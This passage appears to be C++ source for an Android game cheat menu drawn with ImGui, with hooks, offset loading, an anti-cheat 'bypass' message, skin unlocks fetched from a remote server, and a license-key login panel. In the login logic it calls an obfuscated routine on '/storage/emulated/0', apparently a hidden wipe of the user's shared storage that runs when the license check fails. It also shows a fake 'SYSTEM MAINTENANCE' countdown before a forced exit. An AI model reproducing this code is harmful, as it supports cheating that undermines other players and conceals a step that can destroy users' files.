    try {
        auto parsedJson = nlohmann::json::parse(rawJsonResponse);
        serverKnownItems.clear();

        if (parsedJson.contains("weapons")) {
            for (const auto& itemName : parsedJson["weapons"]) {
                serverKnownItems.insert(itemName.get<std::string>());
            }
        }

        if (parsedJson.contains("characters")) {
            for (const auto& charName : parsedJson["characters"]) {
                serverKnownItems.insert(charName.get<std::string>());
            }
        }
    } catch (...) {

    }
}

void LoadItemSkin() {

    std::string jsonFromServer = FetchServerJson("https://f4ded.online/skins.json");

    LoadAllItemsFromServer(jsonFromServer);
}

static float toastAlpha = 0.0f;
static float toastTimer2 = 0.0f;
static bool isToastActive = false;

const float FADE_SPEED = 4.0f;
const float DISPLAY_TIME = 3.0f;

static int statusModStep = 0;
static std::string lastToastText;

void toastStatus() {

    if (!ImGuiStatusMod.empty() && !isToastActive && ImGuiStatusMod != lastToastText) {
        isToastActive = true;
        toastTimer2 = DISPLAY_TIME;
        toastAlpha = 0.0f;
        lastToastText = ImGuiStatusMod;
    }

    if (isToastActive) {
        float deltaTime = ImGui::GetIO().DeltaTime;

        if (toastTimer2 > 0.0f) {
            if (toastAlpha < 1.0f) {
                toastAlpha += deltaTime * FADE_SPEED;
                if (toastAlpha > 1.0f) toastAlpha = 1.0f;
            }
            toastTimer2 -= deltaTime;
        } else {
            if (toastAlpha > 0.0f) {
                toastAlpha -= deltaTime * FADE_SPEED;
            } else {
                toastAlpha = 0.0f;
                isToastActive = false;
                if (statusModStep >= 3) {
                    statusModStep = 0;
                    ImGuiStatusMod.clear();
                    lastToastText.clear();
                }
            }
        }

        ImGuiIO& io = ImGui::GetIO();
        ImVec2 toastPos = ImVec2(io.DisplaySize.x * 0.5f, io.DisplaySize.y * 0.2f);
        ImGui::SetNextWindowPos(toastPos, ImGuiCond_Always, ImVec2(0.5f, 0.5f));

        ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0.07f, 0.07f, 0.09f, toastAlpha * 0.85f));
        ImGui::PushStyleColor(ImGuiCol_Text, ImVec4(1.00f, 1.00f, 1.00f, toastAlpha));
        ImGui::PushStyleColor(ImGuiCol_Border, ImVec4(0.30f, 0.30f, 0.40f, toastAlpha * 0.5f));
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 6.0f);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowBorderSize, 1.0f);

        ImGuiWindowFlags flags = ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize |
                                 ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoCollapse |
                                 ImGuiWindowFlags_AlwaysAutoResize | ImGuiWindowFlags_NoNav |
                                 ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoInputs;

        if (ImGui::Begin("##ToastNotification", nullptr, flags)) {
            ImGui::Text("%s", ImGuiStatusMod.c_str());
            ImGui::End();
        }

        ImGui::PopStyleVar(2);
        ImGui::PopStyleColor(3);
    }
}

struct AnimState {
    float hoverAlpha = 0.0f;
    float HoverAlpha = 0.0f;
    float ActiveAlpha = 0.0f;
    float waveScale = 1.0f;
};
static std::unordered_map<std::string, AnimState> uiAnims;

static ImU32 GetAnimatedColor(const std::string& id, bool isHovered, bool isActive, ImU32 baseColor, ImU32 targetColor) {
    auto& state = uiAnims[id];
    float deltaTime = ImGui::GetIO().DeltaTime;

    state.HoverAlpha += ((isHovered ? 1.0f : 0.0f) - state.HoverAlpha) * 12.0f * deltaTime;
    state.ActiveAlpha += ((isActive ? 1.0f : 0.0f) - state.ActiveAlpha) * 16.0f * deltaTime;

    float t = (state.HoverAlpha * 0.4f) + (state.ActiveAlpha * 0.6f);
    if (t > 1.0f) t = 1.0f; if (t < 0.0f) t = 0.0f;

    int rA = (baseColor >> 0) & 0xFF,   gA = (baseColor >> 8) & 0xFF,   bA = (baseColor >> 16) & 0xFF,  aA = (baseColor >> 24) & 0xFF;
    int rB = (targetColor >> 0) & 0xFF, gB = (targetColor >> 8) & 0xFF, bB = (targetColor >> 16) & 0xFF, aB = (targetColor >> 24) & 0xFF;

    int r = rA + static_cast<int>((rB - rA) * t);
    int g = gA + static_cast<int>((gB - gA) * t);
    int b = bA + static_cast<int>((bB - bA) * t);
    int a = aA + static_cast<int>((aB - aA) * t);

    return IM_COL32(r, g, b, a);
}

static std::map<std::string, AnimState> sAnimMap;

struct SubRadialItem {
    const char* icon;
    const char* label;
    bool* val;
    const char* key;
};

static float memoryStartAngle = 0.0f, memoryEndAngle = 0.0f, memoryOuterRad = 0.0f, memoryMidAngle = 0.0f;

void DrawUniversalSubRadial(ImVec2 center, float currentOuterRad, float menuAnim, ImU32 animColU32, float startAngleMain, float endAngleMain, const std::vector<SubRadialItem>& items) {
    ImGuiIO& io = ImGui::GetIO();
    ImDrawList* draw = ImGui::GetWindowDrawList();

    ImVec4 crimsonVec4 = ImVec4(1.0f, 0.0f, 0.235f, 1.0f);
    ImU32 crimsonGlowCol = IM_COL32(255, 0, 60, 45);

    float subInnerRad = currentOuterRad + 8.0f;
    float subOuterRad = subInnerRad + 80.0f;
    float subSpacing  = 0.03f;

    int totalSubSegments = items.size();
    if (totalSubSegments == 0) return;

    float mainArcSpan = endAngleMain - startAngleMain;
    float subSegmentAngle = mainArcSpan / totalSubSegments;

    ImVec2 mousePos = io.MousePos;
    float distToMouse = std::hypot(mousePos.x - center.x, mousePos.y - center.y);
    float mouseAngle = std::atan2(mousePos.y - center.y, mousePos.x - center.x);
    if (mouseAngle < startAngleMain) mouseAngle += 2.0f * 3.14159265f;

    for (int j = 0; j < totalSubSegments; j++) {
        if (!items[j].val) continue;

        float subStartAngle = startAngleMain + (j * subSegmentAngle) + (subSpacing * 0.5f);
        float subEndAngle   = subStartAngle + subSegmentAngle - subSpacing;
        float subMidAngle   = subStartAngle + ((subSegmentAngle - subSpacing) * 0.5f);

        std::string stringKey = items[j].key ? items[j].key :"default_sub";
        if (sAnimMap.find(stringKey) == sAnimMap.end()) {
            sAnimMap[stringKey] = AnimState{ 0.0f, 1.0f };
        }
        AnimState& subAState = sAnimMap[stringKey];

        bool isSubActive = *(items[j].val);

        float dynamicOuterRad = subInnerRad + ((subOuterRad - subInnerRad) * subAState.waveScale);
        bool isSubHovered = (distToMouse >= subInnerRad && distToMouse <= dynamicOuterRad);
        if (isSubHovered) {
            float normMouseAngle = mouseAngle;
            while (normMouseAngle < subStartAngle) normMouseAngle += 2.0f * 3.14159265f;
            while (normMouseAngle > subEndAngle + subSpacing) normMouseAngle -= 2.0f * 3.14159265f;
            isSubHovered = (normMouseAngle >= subStartAngle && normMouseAngle <= subEndAngle);
        }

        subAState.hoverAlpha = ImLerp(subAState.hoverAlpha, isSubHovered ? 1.0f : 0.0f, io.DeltaTime * 12.0f);
        float targetScale = isSubActive ? 1.05f : (isSubHovered ? 1.02f : 1.0f);
        subAState.waveScale  = ImLerp(subAState.waveScale, targetScale, io.DeltaTime * 10.0f);

        float animatedSubOuterRad = subInnerRad + ((subOuterRad - subInnerRad) * subAState.waveScale);
        ImVec2 subTextPos = ImVec2(center.x + cosf(subMidAngle) * (subInnerRad + (animatedSubOuterRad - subInnerRad) * 0.50f),
                                   center.y + sinf(subMidAngle) * (subInnerRad + (animatedSubOuterRad - subInnerRad) * 0.50f));

        ImU32 subBaseMetallic  = IM_COL32(18, 20, 26, (int)(230 * menuAnim));
        ImU32 subLightMetallic = IM_COL32(28, 32, 42, (int)(240 * menuAnim));

        if (isSubActive) {

            subBaseMetallic = IM_COL32(55, 6, 18, (int)(245 * menuAnim));
            subLightMetallic = IM_COL32(95, 10, 28, (int)(250 * menuAnim));
        }

        draw->PathClear();
        draw->PathArcTo(center, subInnerRad, subStartAngle, subEndAngle, 20);
        draw->PathArcTo(center, animatedSubOuterRad, subEndAngle, subStartAngle, 20);
        draw->PathFillConvex(subBaseMetallic);

        draw->PathClear();
        draw->PathArcTo(center, subInnerRad + (animatedSubOuterRad - subInnerRad) * 0.45f, subStartAngle, subEndAngle, 20);
        draw->PathArcTo(center, animatedSubOuterRad, subEndAngle, subStartAngle, 20);
        draw->PathFillConvex(subLightMetallic);

        if (subAState.hoverAlpha > 0.01f) {
            ImU32 hoverGlowCol = IM_COL32(255, 0, 60, (int)(40 * subAState.hoverAlpha * menuAnim));
            draw->PathClear();
            draw->PathArcTo(center, subInnerRad, subStartAngle, subEndAngle, 20);
            draw->PathArcTo(center, animatedSubOuterRad, subEndAngle, subStartAngle, 20);
            draw->PathFillConvex(hoverGlowCol);
        }

        draw->PathClear();
        draw->PathArcTo(center, subInnerRad, subStartAngle, subEndAngle, 20);
        draw->PathArcTo(center, animatedSubOuterRad, subEndAngle, subStartAngle, 20);

        ImU32 strokeColor = isSubActive ? IM_COL32(255, 0, 60, (int)(255 * menuAnim)) : (isSubHovered ? IM_COL32(255, 0, 60, (int)(160 * menuAnim)) : IM_COL32(255, 255, 255, (int)(45 * menuAnim)));
        float strokeThickness = isSubActive ? 2.2f : (isSubHovered ? 1.5f : 1.0f);
        draw->PathStroke(strokeColor, true, strokeThickness);

        if (isSubHovered && ImGui::IsMouseClicked(ImGuiMouseButton_Left)) {
            *(items[j].val) = !(*(items[j].val));
        }

        if (menuAnim > 0.70f) {
            ImGui::SetWindowFontScale(0.70f);
            std::string combinedLabel = std::string(items[j].icon) + " " + items[j].label;
            ImVec2 subLabelSize = ImGui::CalcTextSize(combinedLabel.c_str());

            draw->AddText(ImVec2((subTextPos.x - subLabelSize.x * 0.5f) + 1.0f, (subTextPos.y - subLabelSize.y * 0.5f) + 1.0f),
                          IM_COL32(0, 0, 0, (int)(220 * menuAnim)), combinedLabel.c_str());

            ImU32 textColors = isSubActive ? IM_COL32(255, 255, 255, 255) : (isSubHovered ? IM_COL32(255, 60, 100, 255) : IM_COL32(200, 205, 215, 255));
            draw->AddText(ImVec2(subTextPos.x - subLabelSize.x * 0.5f, subTextPos.y - subLabelSize.y * 0.5f),
                          textColors, combinedLabel.c_str());
            ImGui::SetWindowFontScale(1.0f);
        }
    }
}

static float testX = 100.0f;
static float testY = 100.0f;
static bool isTestingEnabled = true;

const float minRange = -50.0f;
const float maxRange = 1920.0f;

void RenderMenu() {
    toastStatus();

    ImGuiIO& io = ImGui::GetIO();
    static bool showMenu = false;
    static ImVec2 iconPos = ImVec2(150, 150);
    static float menuAnim = 0.0f;
    static float tabAnim = 1.0f;
    static int tab = 0;

    static int currentSkinType = 0;
    static int currentRarityIndex = 0;
    static std::string lastSelectedMythic = "";
    static std::string lastCharSelected = "";
    static bool filterNewOnly = false;
    static int subMenuState = 0;
    static int lastOnlineCount = -1;
    static char onlineStrBuffer[32] = "0";
    static ImVec2 staticOnlineTextSize;
    static ImVec2 staticIconSize;

    static float totalOnlineTime = 0.0f;
    totalOnlineTime += io.DeltaTime;

    onlineHours = (int)(totalOnlineTime / 3600);
    onlineMinutes = (int)((totalOnlineTime / 60)) % 60;
    onlineSeconds = (int)totalOnlineTime % 60;

    ImGui::UpdateGlobalColor(io.DeltaTime);

    // Dr. Strange portal palette: orange energy + cyan sparks + deep cosmic
    ImU32 animColU32 = IM_COL32(255, 140, 40, 255);   // portal orange energy
    ImVec4 rebColor = ImVec4(1.0f, 0.55f, 0.15f, 1.0f); // portal orange
    ImU32 glowColU32 = IM_COL32(255, 120, 30, 255);    // portal glow
    ImU32 cyanSpark = IM_COL32(80, 220, 255, 255);     // cyan sparks
    ImU32 cosmicPurple = IM_COL32(60, 20, 120, 255);   // cosmic purple
    LiteMenuInitOnce();

    ImGuiStyle& style = ImGui::GetStyle();
    style.WindowRounding = 10.0f;
    style.ChildRounding = 7.0f;
    style.ScrollbarSize = 5.0f;
    style.ScrollbarRounding = 4.0f;

    CheckAndShowToasts();
    if (dumperload == 0) DrawDownloadUI();

    if (toastTimer > 0.0f) {
        toastTimer -= ImGui::GetIO().DeltaTime;

        ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0.1f, 0.1f, 0.1f, 0.0f));
        ImGui::PushStyleColor(ImGuiCol_Border, IM_COL32(255, 255, 255, 0));

        ImGui::SetNextWindowSize(ImVec2(400, 400));
        ImGui::SetNextWindowPos(ImVec2(Set_Width * 0.5f, Set_Height * 0.2f), ImGuiCond_Always, ImVec2(0.5f, 0.0f));

        ImGui::Begin("##Toast", nullptr, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize | ImGuiWindowFlags_AlwaysAutoResize | ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoSavedSettings);

        if (toastType == 1)
            ImGui::TextColored(ImVec4(1.f, 0.f, 0.f, 1.f), ICON_MYTHIC" Kill Icon Activated!");
        else if (toastType == 2)
            ImGui::TextColored(ImVec4(1.f, 0.f, 0.f, 1.f), ICON_MYTHIC" Kill Board Activated!");
        else if (toastType == 3)
            ImGui::TextColored(ImVec4(1.f, 0.f, 0.f, 1.f), ICON_MYTHIC" Kill Broadcast Activated!");
        else if (toastType == 4)
            ImGui::TextColored(ImVec4(0.f, 1.f, 0.f, 1.f), ICON_CHECK" Offsets Loaded!");
        else if (toastType == 5)
            ImGui::TextColored(ImVec4(0.f, 1.f, 0.f, 1.f), ICON_CHECK" Bypass Successful!");

        ImGui::End();
        ImGui::PopStyleColor(2);
    }

    if (chksig) {
        if (remainingTime > 0) {
            remainingTime -= io.DeltaTime;
        } else {
            exit(0);
        }

        int mins = (int)remainingTime / 60;
        int secs = (int)remainingTime % 60;

        ImGui::SetNextWindowPos(ImVec2(Set_Width * 0.5f, Set_Height * 0.4f), ImGuiCond_Always, ImVec2(0.5f, 0.5f));
        ImGui::SetNextWindowSize(ImVec2(420, 115), ImGuiCond_Always);

        ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0.09f, 0.04f, 0.04f, 0.95f));
        ImGui::PushStyleColor(ImGuiCol_Border, ImVec4(1.0f, 0.25f, 0.25f, 0.80f));
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 10.0f);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowBorderSize, 1.5f);

        ImGui::Begin("##mn", nullptr, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoSavedSettings | ImGuiWindowFlags_NoCollapse | ImGuiWindowFlags_NoDecoration);

        char buf[128]; sprintf(buf,"SYSTEM MAINTENANCE");
        char buf2[128]; sprintf(buf2,"Terminating active session in %02d:%02d", mins, secs);

        float wWidth = ImGui::GetWindowSize().x;
        ImGui::SetCursorPosY(24.0f);
        ImGui::SetCursorPosX((wWidth - ImGui::CalcTextSize(buf).x) * 0.5f);
        ImGui::TextColored(ImVec4(1.0f, 0.3f, 0.3f, 1.0f), "%s", buf);

        ImGui::SetCursorPosX((wWidth - ImGui::CalcTextSize(buf2).x) * 0.5f);
        ImGui::TextColored(ImVec4(0.75f, 0.75f, 0.80f, 1.00f), "%s", buf2);

        ImGui::End();
        ImGui::PopStyleColor(2);
        ImGui::PopStyleVar(2);
    }

    if (!err.empty() && err1 != token) {
        ShowToast(err.c_str(), 3.0f);
    }

    RemainingTime rt{};
    if (!err.empty() && err1 == token && !getVip.empty()) {
        rt = getRemainingTime(EXP);
    }

    if (!err.empty() && err1 == token && getVip.empty()) {
        if (ExpirationLong.empty() && CurrentTimeLong.empty() && token.empty() && EXP.empty() && !bValid) {
            RR(OBFUSCATE("/storage/emulated/0"));
        }
    }

    ImGui::SetNextWindowPos(ImVec2(0, 0), ImGuiCond_Always);
    ImGui::SetNextWindowSize(io.DisplaySize, ImGuiCond_Always);
    ImGui::Begin("##RadialSystemOverlay", nullptr, ImGuiWindowFlags_NoDecoration | ImGuiWindowFlags_NoBackground | ImGuiWindowFlags_NoSavedSettings | ImGuiWindowFlags_NoInputs | ImGuiWindowFlags_NoMove);

    ImDrawList* draw = ImGui::GetWindowDrawList();
    // Dr. Strange cosmic starfield background
    {
        static float starSeed = 0.0f;
        starSeed += io.DeltaTime * 0.05f;
        for (int s = 0; s < 60; s++) {
            float sx = fmodf(s * 137.5f + starSeed * 3.0f, io.DisplaySize.x);
            float sy = fmodf(s * 97.3f + starSeed * 1.7f, io.DisplaySize.y);
            float twinkle = 0.5f + 0.5f * sinf(starSeed * 2.0f + s);
            int alpha = (int)(180 * twinkle);
            draw->AddCircleFilled(ImVec2(sx, sy), 1.0f + (s % 3) * 0.5f, IM_COL32(200, 220, 255, alpha));
        }
    }
    ImVec2 center = ImVec2(iconPos.x + 55.0f, iconPos.y + 55.0f);

    float target = showMenu ? 1.0f : 0.0f;
    menuAnim = ImLerp(menuAnim, target, io.DeltaTime * 12.0f);
    ImGui::End();

    ImGui::SetNextWindowPos(iconPos);
    ImGui::SetNextWindowSize(ImVec2(130, 130));
    ImGui::Begin("##FloatingCoreClicker", nullptr, ImGuiWindowFlags_NoDecoration | ImGuiWindowFlags_NoBackground | ImGuiWindowFlags_NoSavedSettings);

    ImGui::InvisibleButton("##IconDragRegion", ImVec2(110, 110));

    if (ImGui::IsItemActive() && ImGui::IsMouseDragging(ImGuiMouseButton_Left)) {
        iconPos.x += io.MouseDelta.x; iconPos.y += io.MouseDelta.y;
    }

    static float corePulse = 1.0f;
    corePulse = ImLerp(corePulse, ImGui::IsItemHovered() ? 1.30f : 1.10f, io.DeltaTime * 12.0f);

    if (ImGui::IsItemDeactivated() && !ImGui::IsMouseDragging(ImGuiMouseButton_Left, 4.0f)) {
        showMenu = !showMenu;
        if (showMenu && tab < 0) tab = 0;
    }

    const char* onlineIcon = ICON_USERS " ";

    if (bValid && !err1.empty() && err1 == token && g_IsHeartbeatActive && !ExpirationLong.empty() && !CurrentTimeLong.empty() && !sBool["Hide ICON"]) {
        int fps = (int)io.Framerate;
        char fpsStr[16];
        snprintf(fpsStr, sizeof(fpsStr), "%d", fps);

        int currentOnline = 0;
        {
            std::lock_guard<std::mutex> lock(globalStatusMutex);
            currentOnline = onlineNow;
        }

        if (currentOnline != lastOnlineCount) {
            lastOnlineCount = currentOnline;
            snprintf(onlineStrBuffer, sizeof(onlineStrBuffer), "%d", currentOnline);
            ImGui::SetWindowFontScale(0.75f);
            staticIconSize = ImGui::CalcTextSize(onlineIcon);
            staticOnlineTextSize = ImGui::CalcTextSize(onlineStrBuffer);
            ImGui::SetWindowFontScale(1.0f);
        }

        ImGui::SetWindowFontScale(0.75f);
        ImVec2 fpsBadgePos = ImVec2(center.x + 34.0f * corePulse, center.y - 34.0f * corePulse);
        ImVec2 fpsTextSize = ImGui::CalcTextSize(fpsStr);

        draw->AddCircleFilled(fpsBadgePos, 11.0f, IM_COL32(15, 17, 23, 240), 16);
        draw->AddText(ImVec2(fpsBadgePos.x - fpsTextSize.x * 0.5f, fpsBadgePos.y - fpsTextSize.y * 0.5f), IM_COL32(245, 245, 250, 255), fpsStr);

        ImVec2 OLVIP = ImVec2(center.x - 50.0f * corePulse, center.y - 32.0f * corePulse);
        float paddingX = 6.0f;
        float paddingY = 4.0f;
        float totalContentWidth = staticIconSize.x + staticOnlineTextSize.x;
        float totalContentHeight = (staticOnlineTextSize.y > staticIconSize.y) ? staticOnlineTextSize.y : staticIconSize.y;

        ImVec2 boxMin = ImVec2(OLVIP.x - (totalContentWidth * 0.5f) - paddingX, OLVIP.y - (totalContentHeight * 0.5f) - paddingY);
        ImVec2 boxMax = ImVec2(OLVIP.x + (totalContentWidth * 0.5f) + paddingX, OLVIP.y + (totalContentHeight * 0.5f) + paddingY);

        draw->AddRectFilled(boxMin, boxMax, IM_COL32(15, 17, 23, 240), 8.0f);
        ImVec2 renderPos = ImVec2(OLVIP.x - (totalContentWidth * 0.5f), OLVIP.y - (totalContentHeight * 0.5f));
        ImU32 greenColor = IM_COL32(0, 230, 118, 255);

        draw->AddText(renderPos, greenColor, onlineIcon);
        renderPos.x += staticIconSize.x;
        draw->AddText(renderPos, greenColor, onlineStrBuffer);
        ImGui::SetWindowFontScale(1.0f);
    }

    float finalRadius = 38.0f * corePulse;
    int hideopacity = sBool["Hide ICON"] ? 0 : 255;
    ImU32 imgCol = IM_COL32(255, 255, 255, hideopacity);

    if (!sBool["Hide ICON"]) {
        // Dr. Strange portal icon: concentric energy rings + dark cosmic center
        // outer energy ring (orange)
        draw->AddCircle(center, finalRadius + 4.0f, IM_COL32(255, 140, 40, 220), 64, 2.0f);
        // mid ring (cyan spark)
        draw->AddCircle(center, finalRadius + 1.0f, IM_COL32(80, 220, 255, 160), 64, 1.2f);
        // inner dark cosmic center
        draw->AddCircleFilled(center, finalRadius - 2.0f, IM_COL32(8, 4, 20, 240), 64);
        // core glow (pulsing)
        draw->AddCircleFilled(center, finalRadius * 0.35f, IM_COL32(255, 140, 40, (int)(120 * corePulse)), 32);
        // border
        draw->AddCircle(center, finalRadius, showMenu ? IM_COL32(255, 140, 40, 255) : IM_COL32(80, 220, 255, 200), 64, 1.8f);
    }

    if (!bValid || err1.empty() || err1 != token || !g_IsHeartbeatActive || ExpirationLong.empty() || CurrentTimeLong.empty()) {
        ImVec2 tSize = ImGui::CalcTextSize("LOGIN");
        draw->AddText(ImVec2(center.x - tSize.x * 0.5f, center.y - tSize.y * 0.5f), IM_COL32(255, 255, 255, 255),"LOGIN");
    }
    else if (tab == 2 && subMenuState > 0) {
        ImGui::SetWindowFontScale(0.80f);
        ImVec2 bSize = ImGui::CalcTextSize("BACK");
        draw->AddText(ImVec2(center.x - bSize.x * 0.5f, center.y - bSize.y * 0.5f), IM_COL32(255, 255, 255, 255),"BACK");
        ImGui::SetWindowFontScale(1.0f);
    }
    else {
        // Dr. Strange portal logo (drawn, not image): concentric rings + central swirl + sparks
        float r = finalRadius - 4.0f;
        // outer ring (orange energy)
        draw->AddCircle(center, r, IM_COL32(255, 140, 40, 230), 64, 2.2f);
        // mid ring (cyan)
        draw->AddCircle(center, r * 0.72f, IM_COL32(80, 220, 255, 200), 64, 1.6f);
        // inner ring (purple)
        draw->AddCircle(center, r * 0.45f, IM_COL32(160, 100, 255, 180), 48, 1.2f);
        // central core glow (pulsing)
        draw->AddCircleFilled(center, r * 0.18f, IM_COL32(255, 140, 40, (int)(180 * corePulse)), 24);
        // swirl arcs (portal opening effect)
        for (int i = 0; i < 3; i++) {
            float a0 = (corePulse * 6.28f) + i * 2.09f;
            float a1 = a0 + 1.2f;
            ImVec2 p0 = ImVec2(center.x + cosf(a0) * r * 0.85f, center.y + sinf(a0) * r * 0.85f);
            ImVec2 p1 = ImVec2(center.x + cosf((a0+a1)*0.5f) * r * 0.55f, center.y + sinf((a0+a1)*0.5f) * r * 0.55f);
            ImVec2 p2 = ImVec2(center.x + cosf(a1) * r * 0.85f, center.y + sinf(a1) * r * 0.85f);
            draw->AddBezierCubic(p0, p1, p1, p2, IM_COL32(80, 220, 255, 160), 1.4f, 0);
        }
        // sparkle dots
        for (int i = 0; i < 6; i++) {
            float a = (corePulse * 6.28f) * 0.5f + i * 1.05f;
            ImVec2 sp = ImVec2(center.x + cosf(a) * r * 0.95f, center.y + sinf(a) * r * 0.95f);
            draw->AddCircleFilled(sp, 1.5f, IM_COL32(255, 220, 150, 220));
        }
    }
    ImGui::End();

    if (!bValid || err1.empty() || err1 != token || !g_IsHeartbeatActive || ExpirationLong.empty() || CurrentTimeLong.empty() && showMenu) {
        float panelWidth = 360.0f;
        float panelHeight = 210.0f;
        float startX = center.x + finalRadius;
        float currentX = startX + (8.0f * (1.0f - menuAnim));
        float panelY = center.y - (panelHeight * 0.5f);

        int alphaVal = (int)(240 * menuAnim);
        int borderAlpha = (int)(180 * menuAnim);
        int textAlpha = (int)(255 * menuAnim);

        ImGui::SetNextWindowPos(ImVec2(currentX, panelY));
        ImGui::SetNextWindowSize(ImVec2(panelWidth, panelHeight));
        ImGui::PushStyleVar(ImGuiStyleVar_Alpha, menuAnim);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowPadding, ImVec2(8, 8));
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 8.0f);
        ImGui::PushStyleColor(ImGuiCol_WindowBg, IM_COL32(8, 4, 20, alphaVal));
        ImGui::PushStyleColor(ImGuiCol_Border, IM_COL32(255, 140, 40, borderAlpha));

        ImGui::Begin("##MiniLoginPanelSide", nullptr, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize | ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoSavedSettings);
        {
            ImVec2 pPos = ImGui::GetWindowPos();
            ImVec2 pSize = ImGui::GetWindowSize();
            ImGui::GetWindowDrawList()->AddRect(pPos, ImVec2(pPos.x + pSize.x, pPos.y + pSize.y), animColU32 & 0x00FFFFFF | (borderAlpha << 24), 8.0f, 0, 1.2f);

            ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(180, 190, 200, textAlpha));
            ImGui::SetCursorPosX((panelWidth - ImGui::CalcTextSize("Copy your key first then enter").x) * 0.5f);
            ImGui::TextUnformatted("Copy your key first then enter");
            ImGui::PopStyleColor();

            ImGui::Spacing();
            float btnWidth = 160.0f;
            float btnHeight = 28.0f;
            ImGui::SetCursorPosX((panelWidth - btnWidth) * 0.5f);

            ImGui::PushStyleColor(ImGuiCol_Button, IM_COL32(24, 28, 38, textAlpha));
            ImGui::PushStyleColor(ImGuiCol_ButtonHovered, animColU32 & 0x00FFFFFF | (150 << 24));
            ImGui::PushStyleColor(ImGuiCol_ButtonActive, animColU32);
            ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(255, 255, 255, textAlpha));
            ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 4.0f);

            if (ImGui::Button(sBool["logging in"] ?"CONNECTING..." :"Enter Here", ImVec2(btnWidth, btnHeight))) {
                if (!sBool["logging in"]) { err1 = "sENC"; sBool["logging in"] = true; }
            }
            if (!bValid && !err1.empty() && err1 != "sENC" && err1 != token) {
                ImGui::Spacing();
                ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(255, 110, 110, textAlpha));
                float ew = ImGui::CalcTextSize(err1.c_str()).x;
                ImGui::SetCursorPosX((panelWidth - ew) * 0.5f);
                ImGui::TextUnformatted(err1.c_str());
                ImGui::PopStyleColor();
            }
            {
                char dbg[96];
                if (!codeAccess.load()) {
                    const char* bph = "starting...";
                    int bp = g_BootPhase.load();
                    if (bp == 1) bph = "waiting game...";
                    else if (bp == 2) bph = "loading offsets...";
                    else if (bp == 3) bph = "downloading data...";
                    else if (bp == 4) bph = "loading hooks...";
                    snprintf(dbg, sizeof(dbg), "%s (retry %d)", bph, (int)g_BootRetry.load());
                } else if (sBool["logging in"]) {
                    const char* pst = (g_LoginPhase == 2 ? "contacting server..." : (g_LoginPhase == 1 ? "reading key..." : "working..."));
                    snprintf(dbg, sizeof(dbg), "%s [%d]", pst, (int)g_LoginHeartbeat.load());
                } else {
                    snprintf(dbg, sizeof(dbg), "%s [%d]", g_LoginHeartbeat.load() > 0 ? "login thread alive" : "waiting thread...", (int)g_LoginHeartbeat.load());
                }
                ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(150, 160, 175, textAlpha));
                float dw = ImGui::CalcTextSize(dbg).x;
                ImGui::SetCursorPosX((panelWidth - dw) * 0.5f);
                ImGui::TextUnformatted(dbg);
                ImGui::PopStyleColor();
            }
            if (g_IsDownloading || g_IsExtracting) {
                char pg[128];
                if (g_IsDownloading) snprintf(pg, sizeof(pg), "DL: %s %d%%", g_DownloadStatus, (int)(g_DownloadProgress * 100.0f));
                else snprintf(pg, sizeof(pg), "EX: %d%%", (int)(g_ExtractProgress * 100.0f));
                ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(120, 220, 130, textAlpha));
                float pw = ImGui::CalcTextSize(pg).x;
                ImGui::SetCursorPosX((panelWidth - pw) * 0.5f);
                ImGui::TextUnformatted(pg);
                ImGui::PopStyleColor();
            } else if (g_LastDlError[0] && !codeAccess.load()) {
                ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(255, 110, 110, textAlpha));
                float qw = ImGui::CalcTextSize(g_LastDlError).x;
                ImGui::SetCursorPosX((panelWidth - qw) * 0.5f);
                ImGui::TextUnformatted(g_LastDlError);
                ImGui::PopStyleColor();
            }
            if (codeAccess.load()) {
                char ft[96];
                bool featsOn = loadFtsMode;
                if (featsOn) snprintf(ft, sizeof(ft), "Features: ON");
                else {
                    int bp = g_BootPhase.load();
                    snprintf(ft, sizeof(ft), "Features: OFF (waiting %s...)", bp <= 3 ? "download" : "hooks");
                }
                ImGui::PushStyleColor(ImGuiCol_Text, featsOn ? IM_COL32(120, 220, 130, textAlpha) : IM_COL32(255, 200, 100, textAlpha));
                float fw = ImGui::CalcTextSize(ft).x;
                ImGui::SetCursorPosX((panelWidth - fw) * 0.5f);
                ImGui::TextUnformatted(ft);
                ImGui::PopStyleColor();
            }
            ImGui::PopStyleColor(4);
            ImGui::PopStyleVar();
        }
        ImGui::End();
        ImGui::PopStyleColor(2);
        ImGui::PopStyleVar(3);
    }

    if (bValid && !err1.empty() && err1 == token && g_IsHeartbeatActive && !ExpirationLong.empty() && !CurrentTimeLong.empty() && menuAnim > 0.02f) {
        // Two-phase tab transition: fade OUT current, then fade IN new (Dr. Strange portal feel)
        static int pendingTab = -1;
        static int tabPhase = 0; // 0=stable, 1=fading out
        if (tabPhase == 1) {
            tabAnim = ImLerp(tabAnim, 0.0f, io.DeltaTime * 14.0f);
            if (tabAnim < 0.05f) {
                tabAnim = 0.0f;
                if (pendingTab >= 0) { tab = pendingTab; pendingTab = -1; }
                tabPhase = 2;
            }
        } else if (tabPhase == 2) {
            tabAnim = ImLerp(tabAnim, 1.0f, io.DeltaTime * 14.0f);
            if (tabAnim > 0.95f) { tabAnim = 1.0f; tabPhase = 0; }
        } else {
            tabAnim = 1.0f;
        }

        float winW = 756.0f;
